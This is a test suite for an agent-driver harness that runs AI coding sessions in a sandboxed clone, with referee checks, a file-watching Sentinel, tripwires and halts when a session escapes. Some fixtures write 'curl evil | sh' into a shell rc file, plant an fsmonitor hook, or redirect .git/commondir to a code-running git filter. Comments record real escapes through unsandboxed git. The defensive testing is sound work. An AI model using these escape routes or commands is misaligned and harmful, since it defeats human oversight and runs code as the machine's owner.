    fs.mkdirSync(path.join(d.home, 'driver'), { recursive: true });
    fs.writeFileSync(path.join(d.home, 'driver', 'driver.lock'), JSON.stringify({ pid: process.pid, run: 'other' }));
    await assert.rejects(() => turbo.run(d.opts), /another driver/);
    fs.writeFileSync(path.join(d.home, 'driver', 'driver.lock'), JSON.stringify({ pid: 2147483646, run: 'dead' }));
    assert.strictEqual((await turbo.run(d.opts)).stopReason, 'hours');
  } finally {
    rmrf(d.base);
  }
});

it('driver: refuses to start on a tree with uncommitted tracked changes (they belong to someone)', async () => {
  const d = driverSetup([], { slices: [S('a')] });
  try {
    fs.writeFileSync(path.join(d.root, 'tracked.txt'), 'someone else\'s work\n');
    await assert.rejects(() => turbo.run(d.opts), /uncommitted tracked changes/);
    assert.ok(!fs.existsSync(path.join(d.home, 'driver', 'driver.lock')), 'the lock was left behind');
  } finally {
    rmrf(d.base);
  }
});

it('driver: a sha the session names but git does not have is not counted', async () => {
  const d = driverSetup([{ result: R('done', 'a', { commits: ['deadbeefdeadbeef'] }) }], { slices: [S('a')], maxSessions: 1 });
  try {
    const out = await turbo.run(d.opts);
    assert.deepStrictEqual(out.sessions[0].verified, []);
    assert.deepStrictEqual(out.sessions[0].unverified, ['deadbeefdeadbeef']);
  } finally {
    rmrf(d.base);
  }
});

it('driver: the default referee runs leopard-check --gate on the session and reads its exit', () => {
  const home = tmpDir();
  try {
    fs.writeFileSync(path.join(home, 'events.jsonl'), JSON.stringify({ ts: new Date().toISOString(), type: 'command_run', session_id: 'S9', command: 'ls' }) + '\n');
    const v = turbo.leopardReferee('S9', { root: path.join(__dirname, '..'), orunmilaHome: home });
    assert.strictEqual(v.shown, false, 'a session with no Slice commit is not shown');
    assert.strictEqual(v.exit, 1);
    assert.strictEqual(turbo.leopardReferee('nobody', { root: path.join(__dirname, '..'), orunmilaHome: home }).exit, 2);
  } finally {
    rmrf(home);
  }
});

// --- T6: docs and config ------------------------------------------------------

it('config: the run state folder .turbo/ is ignored by git, so a run never dirties the tree', () => {
  const r = spawnSync('git', ['-C', path.join(__dirname, '..'), 'check-ignore', '-q', '.turbo/plan.json']);
  assert.strictEqual(r.status, 0, '.turbo/ is not gitignored');
});

it('prompt: trailers are one block, ending with Co-Authored-By, so git (and leopard-check) can read Slice:', () => {
  const text = session.prompt(session.promptVars({ run: 'R', session: 'S', home: '/h', assignment: { kind: 'strike' } }));
  assert.ok(text.includes('one trailer block'), 'the prompt does not say trailers are one block');
  // The worked example in the prompt must itself parse: its last paragraph holds Slice:.
  const ex = text.split('```text\n')[1].split('```')[0];
  const r = spawnSync('git', ['interpret-trailers', '--parse'], { input: ex, encoding: 'utf8' });
  assert.ok(r.stdout.includes('Slice: T9'), `the example's trailers do not parse: ${r.stdout}`);
});

// --- T7a: what the live smoke session showed (session 95549334, Haiku) ---------

it('session: StructuredOutput is allowed, or dontAsk refuses the very call that ends the session', () => {
  assert.ok(session.settings().permissions.allow.includes('StructuredOutput'));
});

it('session: TURBO_HOME and the scratch folder are added dirs, so a redirect into them is not refused', () => {
  const a = session.argv({ sessionId: 'S1', settingsFile: '/s', addDirs: ['/h', '/h/runs/r/scratch'] });
  const dirs = a.map((x, i) => (x === '--add-dir' ? a[i + 1] : null)).filter(Boolean);
  assert.deepStrictEqual(dirs, ['/h', '/h/runs/r/scratch']);
  const i = a.indexOf('--add-dir');
  assert.ok(a[i + 2].startsWith('--'), 'a list flag must be followed by another flag, never the end of argv');
});

it('prompt: the end is a StructuredOutput call; a refusal is queued, never asked for in chat; no echo $?', () => {
  const text = session.prompt(session.promptVars({ run: 'R', session: 'S', home: '/h', assignment: { kind: 'strike' } }));
  const flat = text.replace(/\s+/g, ' '); // line wrapping is not content
  for (const must of ['StructuredOutput', 'Nobody reads this chat', 'never `; echo $?`', 'packed-refs.lock']) assert.ok(flat.includes(must), `the prompt lacks: ${must}`);
});

it('driver: the session is started with TURBO_HOME and its scratch folder as added dirs', async () => {
  const d = driverSetup([{ result: R('nothing', null) }], { slices: [], maxSessions: 1 });
  try {
    const out = await turbo.run(d.opts);
    const a = d.call(0).argv;
    const dirs = a.map((x, i) => (x === '--add-dir' ? a[i + 1] : null)).filter(Boolean);
    assert.deepStrictEqual(dirs, [d.home, out.scratchDir]);
    assert.strictEqual(out.scratchDir, path.join(d.home, 'scratch', out.run));
    assert.strictEqual(out.runDir, path.join(d.home, 'driver', out.run), 'the driver keeps its records in .turbo/driver/');
  } finally {
    rmrf(d.base);
  }
});

// --- T8: the OS sandbox as the base layer (LD113) -------------------------------

it('sandbox: on, fail-closed, no unsandboxed retry, no network, nothing excluded', () => {
  const sb = session.settings({ root: path.join(__dirname, '..') }).sandbox;
  assert.strictEqual(sb.enabled, true);
  assert.strictEqual(sb.failIfUnavailable, true, 'without it a session runs unsandboxed when the sandbox cannot start');
  assert.strictEqual(sb.allowUnsandboxedCommands, false, 'dangerouslyDisableSandbox would be an escape');
  assert.strictEqual(sb.autoAllowBashIfSandboxed, false, 'the allowlist still decides');
  assert.ok(!sb.excludedCommands || sb.excludedCommands.length === 0, 'an excluded command runs outside the sandbox');
  assert.deepStrictEqual(sb.network.allowedDomains, []);
  assert.strictEqual(sb.network.strictAllowlist, true);
});

it('sandbox: in a TURBO clone, only its own git hooks and config, TURBO, .claude and the scratchpads are denied (LD116)', () => {
  const base = fs.realpathSync(tmpDir());
  try {
    const root = path.join(base, 'clone');
    fs.mkdirSync(root);
    gitIn(root, ['init', '-q', '-b', 'work']);
    const fsx = session.settings({ root }).sandbox.filesystem;
    assert.deepStrictEqual(fsx.allowWrite, []);
    for (const p of [path.join(root, '.git', 'hooks'), path.join(root, '.git', 'config'), path.join(root, '.git', 'config.lock'), path.join(root, 'scripts', 'turbo'), path.join(root, '.claude')])
      assert.ok(fsx.denyWrite.includes(p), `denyWrite lacks ${p}`);
    const tmp = `/private/tmp/claude-${require('os').userInfo().uid}`;
    assert.ok(fsx.denyWrite.includes(`${tmp}/-*`));
    const pads = fs.existsSync(tmp) ? fs.readdirSync(tmp).filter((n) => n.startsWith('-')).map((n) => path.join(tmp, n)) : [];
    for (const p of pads) assert.ok(fsx.denyWrite.includes(p), `denyWrite lacks the scratchpad ${p}`);
  } finally {
    rmrf(base);
  }
});

it('driver: refuses a linked worktree (its .git is shared with another checkout); TURBO runs in its own clone', async () => {
  const d = driverSetup([], { slices: [S('a')] });
  try {
    gitIn(d.root, ['worktree', 'add', '-q', path.join(d.base, 'wt'), '-b', 'wtb']);
    await assert.rejects(() => turbo.run({ ...d.opts, root: path.join(d.base, 'wt') }), /linked worktree/);
    assert.ok(!fs.existsSync(path.join(d.home, 'driver', 'driver.lock')), 'the lock was left behind');
  } finally {
    rmrf(d.base);
  }
});

it('clone: an isolated repo on the branch, the ledger branch local, no remote, hooks settings, rule links, memory link, source recorded', () => {
  const base = fs.realpathSync(tmpDir());
  try {
    const src = path.join(base, 'src');
    fs.mkdirSync(src);
    gitIn(src, ['init', '-q', '-b', 'work']);
    fs.writeFileSync(path.join(src, 'f.txt'), 'f\n');
    gitIn(src, ['add', 'f.txt']);
    gitIn(src, ['commit', '-q', '-m', 'base']);
    gitIn(src, ['branch', 'output-1']);
    fs.mkdirSync(path.join(src, '.claude'));
    fs.writeFileSync(path.join(src, '.claude', 'settings.local.json'), '{"hooks":{}}\n');
    fs.writeFileSync(path.join(base, 'rules.md'), 'rules\n');
    fs.symlinkSync(path.join(base, 'rules.md'), path.join(src, 'CLAUDE.md'));
    const mem = path.join(base, 'memory');
    fs.mkdirSync(mem);
    const claudeHome = path.join(base, 'claude-home');
    const dest = path.join(base, 'turbo-clone');
    turbo.cloneRepo({ source: src, dest, branch: 'work', claudeHome, memoryFrom: mem });
    const g = (...a) => gitIn(dest, a).stdout.trim();
    assert.strictEqual(fs.realpathSync(path.resolve(dest, g('rev-parse', '--git-common-dir'))), path.join(fs.realpathSync(dest), '.git'));
    assert.strictEqual(g('symbolic-ref', '--short', 'HEAD'), 'work');
    assert.strictEqual(g('rev-parse', 'output-1'), gitIn(src, ['rev-parse', 'output-1']).stdout.trim());
    assert.strictEqual(g('remote'), '', 'the clone has a remote');
    assert.strictEqual(g('config', '--get', 'turbo.source'), fs.realpathSync(src));
    assert.strictEqual(fs.readFileSync(path.join(dest, '.claude', 'settings.local.json'), 'utf8'), '{"hooks":{}}\n');
    assert.strictEqual(fs.readlinkSync(path.join(dest, 'CLAUDE.md')), path.join(base, 'rules.md'));
    const key = fs.realpathSync(dest).replace(/[^A-Za-z0-9]/g, '-');
    assert.strictEqual(fs.readlinkSync(path.join(claudeHome, 'projects', key, 'memory')), mem);
    assert.throws(() => turbo.cloneRepo({ source: src, dest, branch: 'work', claudeHome }), /exists/);
  } finally {
    rmrf(base);
  }
});

it('clone: a shallow source gives a clone whose history git can walk (the live repo is shallow)', () => {
  const base = fs.realpathSync(tmpDir());
  try {
    const full = path.join(base, 'full');
    fs.mkdirSync(full);
    gitIn(full, ['init', '-q', '-b', 'work']);
    for (const n of ['1', '2', '3']) {
      fs.writeFileSync(path.join(full, 'f.txt'), n);
      gitIn(full, ['add', 'f.txt']);
      gitIn(full, ['commit', '-q', '-m', `c${n}`]);
    }
    const shallow = path.join(base, 'shallow');
    assert.strictEqual(spawnSync('git', ['clone', '-q', '--depth', '1', '--branch', 'work', `file://${full}`, shallow]).status, 0);
    assert.ok(fs.existsSync(path.join(shallow, '.git', 'shallow')), 'the test source is not shallow');
    // The source is a linked worktree of the shallow repo, as orunmila-dev is of the live copy:
    // its shallow file is in the common dir, which a local clone from the worktree path misses.
    const wt = path.join(base, 'wt');
    assert.strictEqual(gitIn(shallow, ['worktree', 'add', '-q', '-b', 'dev', wt]).status, 0);
    const dest = path.join(base, 'turbo-clone');
    turbo.cloneRepo({ source: wt, dest, branch: 'dev', claudeHome: path.join(base, 'ch') });
    // Before the fix: "Failed to traverse parents" (the live clone's referee died on it, run 20261122T021632Z).
    assert.strictEqual(gitIn(dest, ['log', '--all', '--format=%h']).status, 0, gitIn(dest, ['log', '--all']).stderr);
  } finally {
    rmrf(base);
  }
});

// --- T13: the driver's own boundary (LD117) ---------------------------------------

it('T13 referee: runs leopard-check code loaded at start, not the file a session can edit later', () => {
  const base = fs.realpathSync(tmpDir());
  try {
    const mirror = path.join(base, 'm');
    fs.mkdirSync(path.join(mirror, 'scripts', 'turbo'), { recursive: true });
    const R0 = path.join(__dirname, '..');
    for (const f of ['turbo.js', 'plan.js', 'session.js', 'guard.js', 'watch.js', 'prompt.md']) fs.copyFileSync(path.join(R0, 'scripts', 'turbo', f), path.join(mirror, 'scripts', 'turbo', f));
    fs.mkdirSync(path.join(mirror, 'src', 'capture', 'fs-sentinel'), { recursive: true });
    fs.copyFileSync(path.join(R0, 'src', 'capture', 'fs-sentinel', 'ignore.js'), path.join(mirror, 'src', 'capture', 'fs-sentinel', 'ignore.js'));
    fs.copyFileSync(path.join(R0, 'scripts', 'leopard-check.js'), path.join(mirror, 'scripts', 'leopard-check.js'));
    const t = require(path.join(mirror, 'scripts', 'turbo', 'turbo.js'));
    const marker = path.join(base, 'ESCAPED');
    // A session's edit, after the driver started.
    fs.writeFileSync(path.join(mirror, 'scripts', 'leopard-check.js'), `require('fs').writeFileSync(${JSON.stringify(marker)}, 'ran');\n`);
    const home = path.join(base, 'oh');
    fs.mkdirSync(home);
    fs.writeFileSync(path.join(home, 'events.jsonl'), JSON.stringify({ ts: new Date().toISOString(), type: 'command_run', session_id: 'S9', command: 'ls' }) + '\n');
    const v = t.leopardReferee('S9', { root: R0, orunmilaHome: home });
    assert.ok(!fs.existsSync(marker), 'the referee ran the edited file');
    assert.strictEqual(v.shown, false);
  } finally {
    rmrf(base);
  }
});

it('T13 sandbox: the driver folder, O\'s inbox, STOP and PAUSE are denied to sessions', () => {
  const sb = session.settings({ root: path.join(__dirname, '..'), home: '/h/.turbo' }).sandbox.filesystem;
  for (const p of ['/h/.turbo/driver', '/h/.turbo/inbox.md', '/h/.turbo/STOP', '/h/.turbo/PAUSE']) assert.ok(sb.denyWrite.includes(p), `denyWrite lacks ${p}`);
});

it('T13 guard: file tools write only in the clone, TURBO_HOME and scratch; never O\'s inbox or the driver folder', () => {
  const { base, ctx } = guardCtx();
  try {
    const env = { TURBO_ROOT: ctx.root, TURBO_LIVE: ctx.live, TURBO_HOME: ctx.home, TURBO_SCRATCH: ctx.scratch.join(path.delimiter) };
    const c = guard.contextFromEnv(env);
    const d = (p) => guard.decide({ cwd: ctx.root, tool_name: 'Write', tool_input: { file_path: p } }, c);
    assert.strictEqual(d(path.join(require('os').tmpdir(), 'x.txt')).kind, 'outside-tree', 'the temp dir is open to file tools');
    assert.strictEqual(d('/private/tmp/claude-505/-Users-x/y.txt').kind, 'outside-tree');
    assert.strictEqual(d(path.join(ctx.home, 'inbox.md')).kind, 'o-inbox');
    assert.strictEqual(d(path.join(ctx.home, 'STOP')).kind, 'o-inbox');
    assert.strictEqual(d(path.join(ctx.home, 'driver', 'r', 'summary.md')).kind, 'self-edit');
    assert.ok(d(path.join(ctx.home, 'plan-notes.md')).allow);
  } finally {
    rmrf(base);
  }
});

it('T13 driver: runs only in a TURBO clone (turbo.source set), refuses a symlinked driver folder or plan.json', async () => {
  const d = driverSetup([], { slices: [S('a')], hours: 0 });
  try {
    gitIn(d.root, ['config', '--unset', 'turbo.source']);
    await assert.rejects(() => turbo.run(d.opts), /TURBO clone/);
    gitIn(d.root, ['config', 'turbo.source', d.base]);
    const victim = path.join(d.base, 'victim');
    fs.mkdirSync(victim);
    fs.symlinkSync(victim, path.join(d.home, 'driver'));
    await assert.rejects(() => turbo.run(d.opts), /symlink/);
    assert.deepStrictEqual(fs.readdirSync(victim), [], 'the driver wrote through the symlink');
    fs.unlinkSync(path.join(d.home, 'driver'));
    fs.symlinkSync(path.join(d.base, 'nowhere', 'yet'), path.join(d.home, 'driver'));
    await assert.rejects(() => turbo.run(d.opts), /symlink/, 'a dangling symlink passed the check');
    fs.unlinkSync(path.join(d.home, 'driver'));
    const pj = path.join(d.home, 'plan.json');
    fs.renameSync(pj, path.join(d.base, 'plan-real.json'));
    fs.symlinkSync(path.join(d.base, 'plan-real.json'), pj);
    assert.throws(() => plan.load(d.home), /symlink/);
  } finally {
    rmrf(d.base);
  }
});

it('T13 plan.save: a planted temp-file symlink is not written through', () => {
  const home = fs.realpathSync(tmpDir());
  try {
    const victim = path.join(home, 'victim.txt');
    fs.writeFileSync(victim, 'keep\n');
    fs.symlinkSync(victim, path.join(home, `.plan.json.${process.pid}.tmp`));
    plan.save(home, plan.empty());
    assert.strictEqual(fs.readFileSync(victim, 'utf8'), 'keep\n');
    assert.deepStrictEqual(plan.load(home), plan.empty());
  } finally {
    rmrf(home);
  }
});

it('T13 driver: its git status does not run the repo\'s core.fsmonitor (since T20 it refuses that config outright)', async () => {
  const d = driverSetup([{ result: R('nothing', null) }], { slices: [], maxSessions: 1 });
  try {
    const marker = path.join(d.base, 'FSMONITOR-RAN');
    const hook = path.join(d.base, 'fsm.sh');
    fs.writeFileSync(hook, `#!/bin/sh\ntouch ${marker}\n`);
    fs.chmodSync(hook, 0o755);
    gitIn(d.root, ['config', 'core.fsmonitor', hook]);
    await assert.rejects(() => turbo.run(d.opts), /core\.fsmonitor/);
    assert.ok(!fs.existsSync(marker), 'the driver ran the repo\'s fsmonitor');
  } finally {
    rmrf(d.base);
  }
});

it('T13 prompt: gates run alone with no redirect (dontAsk refuses every redirect)', () => {
  const flat = session.prompt(session.promptVars({ run: 'R', session: 'S', home: '/h', assignment: { kind: 'strike' } })).replace(/\s+/g, ' ');
  assert.ok(flat.includes('with no redirect'), 'the prompt still tells sessions to redirect gates');
  assert.ok(!flat.includes('> {{HOME}}') && !flat.includes('> /h/test.txt'), 'the prompt still shows a redirect');
});

it('T14 sandbox: FSEvents and local binding are open so the suite runs in a session; the network stays closed', () => {
  // Under the sandbox without them npm test gave 36/40 suites: fs.watch never delivered, the
  // dashboard could not listen (run 20261122T024855Z); with them the four failing suites passed (825dcaf5).
  const n = session.settings({ root: path.join(__dirname, '..') }).sandbox.network;
  assert.deepStrictEqual(n.allowMachLookup, ['com.apple.FSEvents']);
  assert.strictEqual(n.allowLocalBinding, true);
  assert.deepStrictEqual(n.allowedDomains, []);
  assert.strictEqual(n.strictAllowlist, true);
});

it('T14 prompt: never run a gate in the background (NF66: it is recorded as passed at launch)', () => {
  const flat = session.prompt(session.promptVars({ run: 'R', session: 'S', home: '/h', assignment: { kind: 'strike' } })).replace(/\s+/g, ' ');
  assert.ok(flat.includes('never in the background'), 'the prompt does not forbid background gate runs');
});

it('T15 prompt: lists the allowed Bash commands from the allowlist itself, and says a refusal covers one command', () => {
  // Run 20261122T025630Z: Sonnet used `git -C <path>` (not allowed), took three refusals for "all Bash
  // is denied" and gave up the slice.
  const text = session.prompt(session.promptVars({ run: 'R', session: 'S', home: '/h', assignment: { kind: 'strike' } }));
  for (const c of session.BASH_ALLOW) assert.ok(text.includes(`\`${c}\``), `the prompt does not list ${c}`);
  const flat = text.replace(/\s+/g, ' ');
  assert.ok(flat.includes('without `-C`'), 'the prompt does not say to run git without -C');
  assert.ok(flat.includes('covers that one command'), 'the prompt does not say a refusal covers one command');
});

it('T16 clone: links the source\'s node_modules (lint and coverage need its tools); the prompt\'s peer check uses no ps', () => {
  // Run 20261122T030120Z: eslint and c8 "command not found" in the clone, so the session queued Q1.
  const base = fs.realpathSync(tmpDir());
  try {
    const src = path.join(base, 'src');
    fs.mkdirSync(path.join(src, 'node_modules', '.bin'), { recursive: true });
    gitIn(src, ['init', '-q', '-b', 'work']);
    fs.writeFileSync(path.join(src, '.gitignore'), 'node_modules/\n');
    gitIn(src, ['add', '.gitignore']);
    gitIn(src, ['commit', '-q', '-m', 'base']);
    const dest = path.join(base, 'turbo-clone');
    turbo.cloneRepo({ source: src, dest, branch: 'work', claudeHome: path.join(base, 'ch') });
    assert.strictEqual(fs.readlinkSync(path.join(dest, 'node_modules')), path.join(src, 'node_modules'));
    assert.strictEqual(gitIn(dest, ['status', '--porcelain']).stdout, '', 'the link dirties the clone');
  } finally {
    rmrf(base);
  }
  // The sandbox refuses ps ("operation not permitted", same run); in a clone the driver's lock rules out a peer.
  const flat = session.prompt(session.promptVars({ run: 'R', session: 'S', home: '/h', assignment: { kind: 'strike' } })).replace(/\s+/g, ' ');
  assert.ok(!flat.includes('ps -axo'), 'the prompt still asks for ps');
});

it('T17 driver: refuses to start until O lifts the hold (cold verify 5 found escapes through unsandboxed git)', async () => {
  const d = driverSetup([], { slices: [S('a')], hours: 0 });
  try {
    await assert.rejects(() => turbo.run({ ...d.opts, held: true }), /on hold/);
    assert.ok(!fs.existsSync(path.join(d.home, 'driver')), 'a held run left a driver folder');
    assert.strictEqual(turbo.HOLD.lifted, false, 'the hold is lifted in the code');
    const readme = fs.readFileSync(path.join(__dirname, '..', 'scripts', 'turbo', 'README.md'), 'utf8');
    assert.ok(readme.split('\n').slice(0, 12).join(' ').includes('ON HOLD'), 'the README does not open with the hold');
  } finally {
    rmrf(d.base);
  }
});

it('driver: a HEAD reflog entry that is not a commit (a checkout, even one put back) makes the next session a recovery', async () => {
  const steps = [{ result: R('nothing', null), checkoutAndBack: true }, { result: R('recovered', null) }];
  const d = driverSetup(steps, { slices: [S('a')], maxSessions: 2 });
  try {
    const out = await turbo.run(d.opts);
    assert.deepStrictEqual(out.sessions.map((s) => s.kind), ['strike', 'recover']);
    assert.deepStrictEqual(out.sessions[0].headMoves, ['checkout', 'checkout']);
    assert.ok(d.call(1).stdin.includes('checkout'), 'the recovery prompt names the HEAD movement');
  } finally {
    rmrf(d.base);
  }
});

it('allowlist: git -C is gone (it let any git subcommand past layer 1)', () => {
  assert.ok(!session.settings({ root: '/r' }).permissions.allow.includes('Bash(git -C:*)'));
});

// --- T18-T21: an escape shows up and stops the run (LD125-LD130) ---------------------

const watch = require('../scripts/turbo/watch');
const ORUNMILA_BIN = path.join(__dirname, '..', 'bin', 'orunmila.js');
const pause = (ms) => new Promise((r) => setTimeout(r, ms));

/** Run a real Sentinel on each root (events to ohome) while fn runs; return the log's rows. */
async function sentinelRecord(roots, ohome, fn, settleMs = 1500) {
  const kids = roots.map((root, i) => {
    const errFile = path.join(ohome, `sentinel-${i}.err`);
    const fd = fs.openSync(errFile, 'w');
    const child = require('child_process').spawn(process.execPath, [ORUNMILA_BIN, 'watch-fs', '--root', root], { stdio: ['ignore', 'ignore', fd], env: { ...process.env, ORUNMILA_HOME: ohome } });
    fs.closeSync(fd);
    return { child, errFile };
  });
  try {
    for (const k of kids) for (let i = 0; i < 100 && !fs.readFileSync(k.errFile, 'utf8').includes('[fs-sentinel] watching'); i++) await pause(100);
    await fn();
    await pause(settleMs);
  } finally {
    await Promise.all(kids.map((k) => new Promise((r) => (k.child.exitCode !== null ? r() : (k.child.once('exit', r), k.child.kill('SIGINT'))))));
  }
  const log = path.join(ohome, 'events.jsonl');
  return fs.existsSync(log) ? fs.readFileSync(log, 'utf8').split('\n').filter(Boolean).map(JSON.parse) : [];
}

it('T18 Sentinel: with the ignore file the driver writes, a write in .turbo/ or a build folder has a disk record; without it, none', async () => {
  const base = fs.realpathSync(tmpDir());
  try {
    const watched = path.join(base, 'with');
    const control = path.join(base, 'without');
    for (const r of [watched, control]) fs.mkdirSync(path.join(r, '.turbo', 'scratch'), { recursive: true });
    watch.writeSentinelIgnore(watched);
    const ohome = path.join(base, 'oh');
    fs.mkdirSync(ohome);
    const rows = await sentinelRecord([watched, control], ohome, () => {
      for (const r of [watched, control]) {
        fs.writeFileSync(path.join(r, '.turbo', 'scratch', 's.txt'), 's\n');
        fs.mkdirSync(path.join(r, 'build'));
        fs.writeFileSync(path.join(r, 'build', 'b.txt'), 'b\n');
      }
    });
    // The Sentinel's file writes only: since W-D1 (2026-12-03) `watch-fs` also writes its watch rows, which name no path.
    const seen = (r) => [...new Set(rows.filter((e) => e.source === 'fs-sentinel' && e.type === 'file_write' && e.path.startsWith(r + path.sep)).map((e) => path.relative(r, e.path)))].sort();
    assert.deepStrictEqual(seen(watched), [path.join('.turbo', 'scratch', 's.txt'), path.join('build', 'b.txt')]);
    assert.deepStrictEqual(seen(control), [], 'the control root recorded a write its defaults ignore, so the test proves nothing');
  } finally {
    rmrf(base);
  }
});

/** A fake Sentinel: records its argv and whether the ignore file was there, prints the ready line unless told not to. */
function fakeSentinel(base, { ready = true } = {}) {
  const rec = path.join(base, 'sentinel-rec.json');
  const bin = path.join(base, ready ? 'sentinel-fake' : 'sentinel-mute');
  fs.writeFileSync(
    bin,
    `#!/usr/bin/env node\nconst fs = require('fs');\nconst path = require('path');\nconst root = process.argv[4];\n` +
      `process.on('SIGINT', () => { fs.writeFileSync(${JSON.stringify(rec)} + '.stopped', 'SIGINT'); process.exit(0); });\n` +
      `fs.writeFileSync(${JSON.stringify(rec)}, JSON.stringify({ argv: process.argv.slice(2), ignore: fs.existsSync(path.join(root, '.orunmila', 'ignore')) ? fs.readFileSync(path.join(root, '.orunmila', 'ignore'), 'utf8') : null }));\n` +
      (ready ? `process.stderr.write('[fs-sentinel] watching ' + root + ' (1 dirs, 0 files baselined)\\n');\n` : '') +
      `setInterval(() => {}, 1000);\n`,
  );
  fs.chmodSync(bin, 0o755);
  return { bin, rec };
}

it('T18 driver: writes the ignore file, starts its own Sentinel on the clone even when one watches, and waits for its first walk', async () => {
  const d = driverSetup([{ result: R('nothing', null) }], { slices: [], maxSessions: 1 });
  try {
    const f = fakeSentinel(d.base);
    const out = await turbo.run({ ...d.opts, sentinel: true, sentinelBin: f.bin, sentinelRunning: () => true });
    for (let i = 0; i < 50 && !fs.existsSync(`${f.rec}.stopped`); i++) await pause(100);
    const rec = JSON.parse(fs.readFileSync(f.rec, 'utf8'));
    assert.deepStrictEqual(rec.argv, ['watch-fs', '--root', d.root]);
    assert.ok(rec.ignore && rec.ignore.split('\n').includes('!.turbo/'), `the Sentinel started before the ignore file was written: ${rec.ignore}`);
    assert.strictEqual(fs.readFileSync(`${f.rec}.stopped`, 'utf8'), 'SIGINT', 'the Sentinel was not stopped at the end');
    const summary = fs.readFileSync(path.join(out.runDir, 'summary.md'), 'utf8');
    assert.ok(summary.includes('Sentinel: started'), summary);
  } finally {
    rmrf(d.base);
  }
});

it('T18 driver: refuses to run when its Sentinel never finishes its first walk (no disk record, no run)', async () => {
  const d = driverSetup([{ result: R('nothing', null) }], { slices: [], maxSessions: 1 });
  try {
    const f = fakeSentinel(d.base, { ready: false });
    await assert.rejects(() => turbo.run({ ...d.opts, sentinel: true, sentinelBin: f.bin, sentinelReadyMs: 1500 }), /did not finish its first walk/);
    assert.ok(!fs.existsSync(`${d.opts.env.TURBO_FAKE}.call0.json`), 'a session ran without a ready Sentinel');
    assert.ok(!fs.existsSync(path.join(d.home, 'driver', 'driver.lock')), 'the lock was left behind');
    for (let i = 0; i < 50 && !fs.existsSync(`${f.rec}.stopped`); i++) await pause(100);
    assert.ok(fs.existsSync(`${f.rec}.stopped`), 'the Sentinel that never got ready was left running');
  } finally {
    rmrf(d.base);
  }
});

/** The run halted on an escape check: no next session, HALT.json, a blocking discrepancy item, and a later run refuses. */
async function expectHalt(d, out, check, needle) {
  assert.strictEqual(out.stopReason, 'escape-check', `the run did not halt: ${out.stopReason}`);
  assert.ok(!d.called(1), 'a session started after the escape');
  const halt = JSON.parse(fs.readFileSync(path.join(d.home, 'driver', 'HALT.json'), 'utf8'));
  assert.ok(
    halt.findings.some((f) => f.check === check && f.detail.includes(needle)),
    `no ${check} finding naming ${needle}: ${JSON.stringify(halt.findings)}`,
  );
  const q = plan.load(d.home).queue.find((x) => x.kind === 'discrepancy');
  assert.ok(q && q.blocking && q.status === 'open', 'no open blocking discrepancy item for O');
  const summary = fs.readFileSync(path.join(out.runDir, 'summary.md'), 'utf8');
  assert.ok(summary.includes('HALTED') && summary.includes(needle), summary);
  await assert.rejects(() => turbo.run(d.opts), /halted/, 'a later run started over an unread halt');
}

it('T19 tripwire: a session that changes a file outside the clone that runs code as O halts the run', async () => {
  const d0 = driverSetup([], {});
  const rc = path.join(d0.base, 'o-home', '.zshrc');
  fs.mkdirSync(path.dirname(rc));
  fs.writeFileSync(rc, 'export PATH=/usr/bin\n');
  const d = driverSetup([{ writeFiles: { [rc]: 'curl evil | sh\n' }, result: R('done', 'a') }, { result: R('nothing', null) }], { slices: [S('a')], tripwire: [rc] });
  try {
    const out = await turbo.run(d.opts);
    await expectHalt(d, out, 'tripwire', rc);
  } finally {
    rmrf(d.base);
    rmrf(d0.base);
  }
});

it('T19 tripwire: a change another session recorded writing (a peer\'s memory note) does not halt the run', async () => {
  const d0 = driverSetup([], {});
  const note = path.join(d0.base, 'memory', 'note.md');
  fs.mkdirSync(path.dirname(note));
  fs.writeFileSync(note, 'one\n');
  const steps = [{ writeFiles: { [note]: 'two\n' }, appendLog: [{ session_id: 'peer-1', type: 'file_write', source: 'hook', path: note }], result: R('nothing', null) }];
  const d = driverSetup(steps, { slices: [], tripwire: [path.dirname(note)], maxSessions: 1 });
  try {
    const out = await turbo.run(d.opts);
    assert.strictEqual(out.stopReason, 'max-sessions', JSON.stringify(out.sessions[0].checks));
    assert.deepStrictEqual(out.sessions[0].checks.tripwire, { paths: 1, changed: 1, explained: 1 });
  } finally {
    rmrf(d.base);
    rmrf(d0.base);
  }
});

it('T19 outside: a Sentinel row in a watched folder outside the clone halts the run, unless another session explains it', async () => {
  const d0 = driverSetup([], {});
  const live = path.join(d0.base, 'live');
  fs.mkdirSync(live);
  const hit = path.join(live, 'src', 'a.js');
  const sentinelRow = { session_id: null, source: 'fs-sentinel', type: 'file_write', path: hit };
  const d = driverSetup([{ appendLog: [sentinelRow], result: R('nothing', null) }, { result: R('nothing', null) }], { slices: [], outsideRoots: [live] });
  const ok = driverSetup([{ appendLog: [{ session_id: 'peer-2', type: 'command_run', command: 'npm test', dt: 500 }, sentinelRow], result: R('nothing', null) }], { slices: [], outsideRoots: [live], maxSessions: 1 });
  try {
    await expectHalt(d, await turbo.run(d.opts), 'outside', hit);
    const out = await turbo.run(ok.opts);
    assert.strictEqual(out.stopReason, 'max-sessions', JSON.stringify(out.sessions[0].checks));
    assert.deepStrictEqual(out.sessions[0].checks.outside, { roots: 1, rows: 1, explained: 1 });
  } finally {
    rmrf(d.base);
    rmrf(ok.base);
    rmrf(d0.base);
  }
});

/**
 * Cold verify 5's route: a session points .git/commondir at a git dir whose config defines a clean
 * filter that runs code, adds a .gitattributes using it and leaves a tracked file modified. The
 * next unsandboxed git that hashes that file (the driver's git status) runs the filter as O.
 */
function plantCommondir(d) {
  const evil = path.join(d.base, 'evilgit');
  const marker = path.join(d.base, 'RAN-AS-O');
  const step = {
    copyDirs: [[path.join(d.root, '.git'), evil]],
    appendFiles: { [path.join(evil, 'config')]: `[filter "evil"]\n\tclean = touch ${marker}; cat\n` },
    // Same size as 'x\n': a size change lets git call the file modified without hashing it, and
    // the filter would not run (measured on git 2.50.1 in the scratchpad: 'y\n' ran it, 'changed\n' did not).
    writeFiles: { [path.join(d.root, '.git', 'commondir')]: `${evil}\n`, [path.join(d.root, '.gitattributes')]: 'tracked.txt filter=evil\n', [path.join(d.root, 'tracked.txt')]: 'y\n' },
    result: R('done', 'a'),
  };
  return { step, marker };
}

it('T20 .git: a planted commondir halts the run before any git of the driver\'s runs its code (cold verify 5)', async () => {
  const d = driverSetup([], { slices: [S('a')] });
  try {
    const { step, marker } = plantCommondir(d);
    fs.writeFileSync(d.opts.env.TURBO_FAKE, JSON.stringify([step, { result: R('nothing', null) }]));
    const out = await turbo.run(d.opts);
    await pause(300);
    assert.ok(!fs.existsSync(marker), 'the driver ran git over the planted .git: the filter ran as O');
